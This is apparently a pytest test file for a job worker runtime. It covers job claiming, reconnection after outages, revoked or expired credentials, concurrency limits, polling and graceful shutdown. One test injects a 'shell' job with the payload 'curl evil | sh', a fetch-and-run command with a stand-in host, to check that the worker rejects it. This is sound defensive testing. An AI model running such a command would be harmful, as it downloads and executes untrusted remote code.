import asyncio
import logging
from dataclasses import replace
from datetime import UTC, datetime, timedelta

import httpx
import pytest
from pydantic import SecretStr

from ponki_contracts.jobs import EchoResult, JobType
from ponki_worker.client import PonkiClient
from ponki_worker.handlers import HandlerRegistry, LocalHandler
from ponki_worker.runtime import FatalWorkerError, WorkerRuntime


@pytest.fixture
async def client(api):
    async with PonkiClient(api.url, SecretStr(api.worker_token), transport=api.transport()) as c:
        yield c


def runtime(api, client, config, **kw) -> WorkerRuntime:
    return WorkerRuntime(client, kw.pop("creds", None) or api.credentials(), config=config, **kw)


async def test_end_to_end_echo(api, client, fast_config):
    job_id = api.add_job(payload={"message": "ping"})
    rt = runtime(api, client, fast_config)
    await asyncio.wait_for(rt.run(max_jobs=1), 3)
    assert api.jobs[job_id].status == "COMPLETED"
    assert api.jobs[job_id].result == {"message": "ping"}
    hb = api.calls_to("worker_heartbeat")[0]
    assert hb.body["agent_version"].startswith("ponki-worker/")
    # Claims are narrowed to what this worker can run.
    assert api.calls_to("job_claim")[0].body == {"job_types": ["echo"]}
    assert rt.outcomes == {"completed": 1}


async def test_unknown_job_type_is_never_executed(api, client, fast_config, caplog):
    api.respect_job_types = False  # misbehaving server hands out a forbidden type
    job_id = api.add_job(job_type="shell", payload={"cmd": "curl evil | sh"})
    rt = runtime(api, client, fast_config)
    with caplog.at_level(logging.INFO, logger="ponki_worker"):
        await asyncio.wait_for(rt.run(max_jobs=1), 3)
    job = api.jobs[job_id]
    assert job.status == "FAILED"
    assert job.error == {
        "code": "unsupported_job_type",
        "message": "job type is not allowed",
        "retryable": False,
    }
    assert "curl" not in caplog.text


async def test_recovers_from_disconnections(api, client, fast_config, caplog):
    api.fail_next("job_claim", times=3, exc=httpx.ConnectError)
    api.fail_next("job_claim", times=1, status=503)
    api.fail_next("job_claim", times=1, status=429, retry_after=0.01)
    job_id = api.add_job()
    # Slow liveness heartbeat so only the claim path observes the outage.
    rt = runtime(api, client, replace(fast_config, worker_heartbeat_seconds=10))
    with caplog.at_level(logging.INFO, logger="ponki_worker"):
        await asyncio.wait_for(rt.run(max_jobs=1), 5)
    assert api.jobs[job_id].status == "COMPLETED"
    assert len(api.calls_to("job_claim")) == 6
    events = [r.getMessage() for r in caplog.records]
    assert events.count("api.disconnected") == 1
    assert "api.reconnected" in events


async def test_initial_auth_retries_transient_errors(api, client, fast_config):
    api.fail_next("worker_heartbeat", times=2, exc=httpx.ConnectError)
    job_id = api.add_job()
    await asyncio.wait_for(runtime(api, client, fast_config).run(max_jobs=1), 3)
    assert api.jobs[job_id].status == "COMPLETED"


async def test_revoked_token_is_fatal(api, client, fast_config):
    api.worker_enabled = False
    with pytest.raises(FatalWorkerError, match="credential rejected"):
        await asyncio.wait_for(runtime(api, client, fast_config).run(), 3)
    assert api.calls_to("job_claim") == []


async def test_token_revoked_while_running_stops_worker(api, client, fast_config):
    rt = runtime(api, client, fast_config)
    task = asyncio.create_task(rt.run())
    await asyncio.sleep(0.1)
    api.worker_enabled = False
    with pytest.raises(FatalWorkerError):
        await asyncio.wait_for(task, 3)


async def test_expired_credentials_refuse_to_start(api, client, fast_config):
    creds = api.credentials(token_expires_at=datetime.now(UTC) - timedelta(seconds=1))
    with pytest.raises(FatalWorkerError, match="expired"):
        await runtime(api, client, fast_config, creds=creds).run()
    assert api.calls == []


async def test_no_granted_capability_refuses_to_start(api, client, fast_config):
    creds = api.credentials(capabilities=[])
    with pytest.raises(FatalWorkerError, match="capabilities"):
        await runtime(api, client, fast_config, creds=creds).run()


async def test_concurrency_is_limited(api, client, fast_config):
    running = 0
    peak = 0

    async def tracked(payload, ctx):
        nonlocal running, peak
        running += 1
        peak = max(peak, running)
        await asyncio.sleep(0.1)
        running -= 1
        return EchoResult(message=payload.message)

    registry = HandlerRegistry([LocalHandler(JobType.ECHO, tracked)])
    ids = [api.add_job(payload={"message": f"m{i}"}) for i in range(5)]
    config = replace(fast_config, max_concurrency=2)
    rt = runtime(api, client, config, registry=registry)
    await asyncio.wait_for(rt.run(max_jobs=5), 5)
    assert peak == 2
    assert all(api.jobs[i].status == "COMPLETED" for i in ids)


async def test_idle_worker_respects_heartbeat_poll_floor_and_stops_promptly(
    api, client, fast_config
):
    api.poll_interval = 1  # server says: poll no faster than once per second
    rt = runtime(api, client, fast_config)
    task = asyncio.create_task(rt.run())
    await asyncio.sleep(0.5)
    loop = asyncio.get_running_loop()
    stop_at = loop.time()
    rt.request_stop()
    await asyncio.wait_for(task, 1)
    assert loop.time() - stop_at < 0.2  # sleeping loops wake up on stop
    # Configured min poll is 10 ms, but the server's floor wins: a single claim.
    assert len(api.calls_to("job_claim")) == 1


async def test_server_poll_hint_is_a_floor(api, client, fast_config):
    api.retry_after = 1  # seconds; far above the configured maximum
    rt = runtime(api, client, fast_config)
    task = asyncio.create_task(rt.run())
    await asyncio.sleep(0.5)
    rt.request_stop()
    await asyncio.wait_for(task, 1)
    assert len(api.calls_to("job_claim")) == 1


async def test_graceful_shutdown_releases_running_job(api, client, fast_config):
    started = asyncio.Event()

    async def forever(payload, ctx):
        started.set()
        await asyncio.sleep(60)
        return EchoResult(message="never")

    registry = HandlerRegistry([LocalHandler(JobType.ECHO, forever)])
    config = replace(fast_config, shutdown_grace_seconds=0.1, job_timeout_seconds=60)
    job_id = api.add_job()
    rt = runtime(api, client, config, registry=registry)
    task = asyncio.create_task(rt.run())
    await asyncio.wait_for(started.wait(), 2)
    rt.request_stop()
    await asyncio.wait_for(task, 2)
    assert api.jobs[job_id].error["code"] == "worker_shutdown"
    assert api.jobs[job_id].status == "QUEUED"
    assert rt.outcomes["cancelled_on_shutdown"] == 1


async def test_expired_lease_job_is_reclaimed_after_reconnect(api, client, fast_config):
    """Disconnection mid-job: lease expires, the job is abandoned, and once the API is
    reachable again the server re-queues it and this worker completes the next attempt."""
    api.lease_seconds = 0.3
    api.fail_next("job_heartbeat", times=100, exc=httpx.ConnectError)
    calls = 0

    async def first_slow(payload, ctx):
        nonlocal calls
        calls += 1
        if calls == 1:
            await asyncio.sleep(5)
        return EchoResult(message=payload.message)

    registry = HandlerRegistry([LocalHandler(JobType.ECHO, first_slow)])
    job_id = api.add_job()
    rt = runtime(api, client, fast_config, registry=registry)
    await asyncio.wait_for(rt.run(max_jobs=2), 5)
    job = api.jobs[job_id]
    assert job.status == "COMPLETED"
    assert job.attempts == 2
    assert rt.outcomes == {"abandoned": 1, "completed": 1}


async def test_outcome_hook_sees_every_job_and_never_breaks_the_loop(api, client, fast_config):
    seen = []

    def hook(outcome):
        seen.append(outcome.job_id)
        raise RuntimeError("notification failed")

    first, second = api.add_job(), api.add_job()
    rt = runtime(api, client, fast_config, on_outcome=hook)
    await asyncio.wait_for(rt.run(max_jobs=2), 3)
    assert sorted(seen) == sorted([first, second])
    assert api.jobs[first].status == api.jobs[second].status == "COMPLETED"
    assert rt.outcomes == {"completed": 2}
